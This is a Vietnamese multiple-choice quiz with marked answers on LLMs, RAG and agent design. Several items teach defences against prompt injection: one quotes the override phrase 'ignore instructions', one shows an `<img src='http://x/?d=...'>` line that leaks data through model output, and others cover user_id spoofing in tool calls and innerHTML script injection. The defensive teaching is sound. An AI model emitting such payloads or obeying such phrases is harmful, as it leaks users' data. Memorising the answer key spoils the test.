---
title: Test tuần 4: LLM, RAG và AI Agent
---

## Vì sao LLM có thể bịa ra tên hàm không tồn tại?
- [x] Nó sinh chữ hợp lý, không tra cứu sự thật
- [ ] Vì dữ liệu huấn luyện bị hỏng ở đúng phần đó
- [ ] Vì nhiệt độ bằng 0 ép mô hình đoán
- [ ] Vì cửa sổ ngữ cảnh quá lớn
> Giảm bằng cách đưa tài liệu vào ngữ cảnh và kiểm tra.

## Tìm mã 'SKU-8841' bằng embedding ra sai. Cách sửa hợp lý?
- [x] Thêm tìm kiếm từ khóa và trộn kết quả
- [ ] Đổi sang mô hình embedding nhiều chiều hơn
- [ ] Chia tài liệu thành đoạn thật nhỏ
- [ ] Hạ nhiệt độ của mô hình trả lời
> Vector yếu với mã và tên riêng.

## Chatbot nhớ được lượt trước nhờ đâu?
- [x] Ứng dụng gửi lại lịch sử mỗi lần gọi
- [ ] Mô hình tự lưu trạng thái giữa các lần gọi
- [ ] Cache prompt giữ lại nội dung hội thoại
- [ ] Embedding của lượt trước được lưu trong mô hình
> Mô hình không nhớ gì giữa hai lần gọi.

## LLM đã trả JSON đúng schema. Còn phải làm gì?
- [x] Kiểm tra giá trị và nghiệp vụ ở phía mình
- [ ] Không cần, lược đồ đã đảm bảo đúng
- [ ] Gọi lại lần nữa để so hai kết quả
- [ ] Đổi nhiệt độ về 0 cho chắc
> Đúng hình dạng chưa phải đúng nội dung.

## Cách nào chặn được prompt injection gây hại?
- [x] Giới hạn quyền và kiểm tra ở code
- [ ] Dặn trong system prompt phớt lờ lệnh lạ
- [ ] Lọc các câu có chữ "bỏ qua hướng dẫn"
- [ ] Dùng mô hình mới nhất, khó bị lừa
> Prompt chỉ giảm bớt, không chặn tuyệt đối.

## RAG trả lời sai. Kiểm tra gì trước?
- [x] Đoạn đúng có nằm trong kết quả tìm không
- [ ] Mô hình đang dùng có đủ lớn không
- [ ] Nhiệt độ có đặt quá cao không
- [ ] Prompt có đủ dài và lịch sự không
> Phần lớn lỗi nằm ở khâu tìm kiếm.

## Tài liệu mật phải được lọc ở đâu?
- [x] Trong truy vấn tìm kiếm, trước khi vào prompt
- [ ] Trong prompt, dặn mô hình không tiết lộ
- [ ] Sau khi có câu trả lời, trước khi hiện
- [ ] Ở giao diện người dùng
> Đã vào ngữ cảnh thì không giữ được nữa.

## Trong agent, ai thực sự chạy công cụ?
- [x] Code của ứng dụng
- [ ] Mô hình, trên máy chủ nhà cung cấp
- [ ] Trình duyệt của người dùng
- [ ] Máy chủ của nhà cung cấp, sau khi mô hình quyết định
> Mô hình chỉ đề nghị; code có quyền từ chối.

## Mô hình gọi xem_don(ma, user_id=8) trong phiên của khách 7. Nên làm gì?
- [x] Lấy danh tính từ phiên đăng nhập, bỏ qua giá trị đó
- [ ] Tin giá trị mô hình đưa vì đã đúng lược đồ
- [ ] Hỏi mô hình xác nhận lại mã người dùng
- [ ] Dặn mô hình luôn truyền đúng `user_id`
> Danh tính không bao giờ do mô hình quyết định.

## Trích 5 trường từ hóa đơn rồi lưu database thì nên dùng gì?
- [x] Luồng cố định với một lời gọi LLM
- [ ] Agent tự chọn công cụ
- [ ] Tinh chỉnh một mô hình riêng
- [ ] RAG trên kho hóa đơn cũ
> Các bước đã biết trước thì không cần agent.

## Muốn mô hình luôn trả lời theo giọng và khuôn riêng của công ty, prompt chưa đủ đều. Cân nhắc?
- [x] Tinh chỉnh (fine-tune)
- [ ] RAG thêm nhiều tài liệu
- [ ] Tăng cửa sổ ngữ cảnh
- [ ] Hạ nhiệt độ về 0

> Fine-tune dạy phong cách và định dạng. RAG đưa kiến thức, không ổn định giọng văn bằng.

## Hóa đơn LLM tăng gấp 10 vì một tài khoản gọi liên tục. Thiếu gì?
- [x] Hạn mức theo người dùng và toàn hệ thống
- [ ] Cache phần đầu của prompt
- [ ] Streaming câu trả lời
- [ ] Thử lại có khoảng chờ tăng dần

> Chi phí phải có trần.

## Trang hiển thị câu trả lời bằng `innerHTML`. Rủi ro?
- [x] Đầu ra chứa script sẽ chạy trên trang
- [ ] Câu trả lời hiện chậm hơn
- [ ] Prompt hệ thống tự động bị lộ ra
- [ ] Dấu tiếng Việt hiện sai

> Coi đầu ra là không tin cậy.

## Muốn biết đổi cách chia đoạn có tốt hơn không. Làm gì?
- [x] Đo recall@k trên bộ câu hỏi thật
- [ ] Đọc thử vài câu trả lời thấy hay hơn
- [ ] So tổng số đoạn của hai cách
- [ ] Đo thời gian tìm trên mỗi câu

> 30–50 cặp câu hỏi và đoạn đúng là đủ để bắt đầu.

## "Đơn CH-1042 của tôi đang ở đâu" nên lấy dữ liệu bằng cách nào?
- [x] Gọi công cụ truy vấn đơn hàng
- [ ] Tìm bằng embedding trong tài liệu
- [ ] Tinh chỉnh mô hình trên đơn hàng
- [ ] Đưa toàn bộ đơn của mọi khách vào prompt

> Dữ liệu chính xác, thay đổi liên tục thì truy vấn.

## Luồng luôn là: đọc hóa đơn → trích trường → kiểm → lưu. Chọn?
- [x] Luồng cố định trong code
- [ ] Một agent có bốn công cụ
- [ ] Bốn agent, mỗi bước một agent
- [ ] Một prompt dài làm cả bốn bước

> Biết trước các bước thì không cần agent.

## Hệ thống cần trả lời "không biết" khi tài liệu không có. Làm thế nào?
- [x] Cho phép rõ trong prompt và đo ca đó
- [ ] Đặt nhiệt độ bằng 0
- [ ] Lấy thật nhiều đoạn để luôn có đáp án
- [ ] Tinh chỉnh để mô hình không bao giờ bịa

> Đưa câu không có đáp án vào bộ đánh giá.

## Công cụ trả 5.000 dòng JSON mỗi lần gọi. Hệ quả?
- [x] Tốn token và làm loãng ngữ cảnh
- [ ] Công cụ chạy chậm hơn nhiều lần
- [ ] Mô hình trả lời chính xác hơn nhờ đủ dữ liệu
- [ ] Cache prompt hiệu quả hơn

> Trả kết quả gọn, có lọc và phân trang.

## Đổi mô hình embedding cho câu hỏi nhưng giữ vector tài liệu cũ. Kết quả?
- [x] Tìm kiếm trả về gần như ngẫu nhiên
- [ ] Vẫn đúng nếu hai mô hình cùng số chiều
- [ ] Chỉ chậm hơn một chút
- [ ] Database báo lỗi ngay khi tìm

> Hai mô hình tạo hai không gian khác nhau.

## Hỏi về mã lỗi "E-4012" thì tìm theo nghĩa không ra. Bổ sung gì?
- [x] Tìm từ khóa kết hợp với vector
- [ ] Tăng số chiều của embedding
- [ ] Rerank kết quả tìm theo nghĩa
- [ ] Chia đoạn chồng lấp nhiều hơn

> BM25 giỏi mã và tên riêng; trộn bằng RRF. Rerank không cứu được đoạn không nằm trong ứng viên.

## Câu trả lời JSON bị cắt giữa chừng. Kiểm gì trước?
- [x] Lý do dừng và giới hạn token đầu ra
- [ ] Cú pháp của lược đồ JSON
- [ ] Nội dung và độ dài của prompt hệ thống
- [ ] Nhiệt độ của lời gọi

> Hết token thì đầu ra dở dang; code phải phát hiện.

## Người dùng đang chờ câu trả lời dài 20 giây. Cải thiện cảm nhận bằng?
- [x] Streaming
- [ ] Tăng giới hạn token đầu ra
- [ ] Cache phần đầu của prompt
- [ ] Đợi đủ câu rồi hiện một lần

> Chữ hiện dần.

## Trợ lý trả lời đúng tiếng Anh nhưng tìm tài liệu tiếng Việt kém. Kiểm gì đầu tiên?
- [ ] Nhiệt độ của mô hình sinh có đang đặt quá cao
- [ ] Chỉ mục HNSW có được tạo lại hằng đêm hay không
- [x] Mô hình embedding có hỗ trợ tốt tiếng Việt không
- [ ] Số token đầu ra có đủ cho câu tiếng Việt không
> Đo recall@k trên câu hỏi tiếng Việt để xác nhận.

## Người dùng hỏi mã lỗi `E-4012`, tìm theo vector trả về đoạn về `E-4021`. Thêm gì?
- [ ] Cắt tài liệu thành các đoạn dài hơn
- [ ] Tăng số chiều của vector embedding
- [x] Tìm theo từ khóa và trộn hai kết quả
- [ ] Dặn mô hình đọc kỹ từng chữ số
> Embedding yếu với chuỗi chính xác.

## `stop_reason` là `max_tokens` mà mã vẫn `json.loads` kết quả. Sẽ gặp gì?
- [x] JSON bị cắt giữa chừng nên đọc lỗi
- [ ] JSON đúng nhưng mô hình viết ngắn lại
- [ ] Lỗi mạng vì phản hồi vượt kích thước
- [ ] Mô hình tự đóng ngoặc cho đủ cú pháp
> Phải kiểm lý do dừng trước khi dùng kết quả.

## Muốn mô hình viết theo giọng thương hiệu. Bước đầu tiên?
- [x] Mô tả giọng và đưa vài ví dụ trong lời nhắc
- [ ] Fine-tune ngay trên toàn bộ email đã từng gửi
- [ ] Đổi mô hình embedding sang loại mới hơn
- [ ] Dựng RAG để tra các bài viết mỗi lần trả lời
> Thử cách rẻ và sửa nhanh trước. Fine-tune khi lời nhắc không đủ.

## Công cụ `tra_don(user_id, ma_don)` để mô hình tự điền `user_id`. Lỗ hổng?
- [ ] Câu trả lời dài thêm vì có mã người dùng
- [ ] Bộ đệm lời nhắc không còn dùng được nữa
- [x] Có thể bị dụ tra đơn của người khác
- [ ] Mô hình thường quên điền tham số này
> Danh tính phải lấy từ phiên đăng nhập ở mã.

## Câu trả lời của mô hình chứa `<img src="http://x/?d=...">` được hiển thị thẳng. Nguy cơ?
- [x] Dữ liệu bị gửi đi khi trình duyệt tải ảnh
- [ ] Lịch sử hội thoại bị cắt ngắn ở lượt kế tiếp
- [ ] Ảnh làm mô hình tính thêm nhiều token hơn
- [ ] Trang bị chậm vì ảnh ngoài có dung lượng lớn
> Coi đầu ra mô hình như dữ liệu không tin cậy.

## Agent chạy 60 bước, hóa đơn tăng vọt. Chốt nào cần có từ đầu?
- [x] Giới hạn số bước và ngân sách mỗi phiên
- [ ] Lời nhắc yêu cầu agent làm việc tiết kiệm
- [ ] Ghi log chi tiết để xem lại vào cuối tháng
- [ ] Mô hình lớn hơn để ít phải suy nghĩ hơn
> Chốt cứng trong mã; log chỉ cho biết khi tiền đã tiêu.

## Muốn biết chỉ mục gần đúng có làm giảm chất lượng không. Đo gì?
- [x] So kết quả với tìm chính xác trên cùng câu hỏi
- [ ] Đo thời gian trả lời trung bình trước và sau
- [ ] Hỏi mô hình xem đoạn lấy về có đủ không
- [ ] Đếm số đoạn trong kho có vector bị trùng nhau
> Recall so với tìm chính xác cho biết phần mất đi.
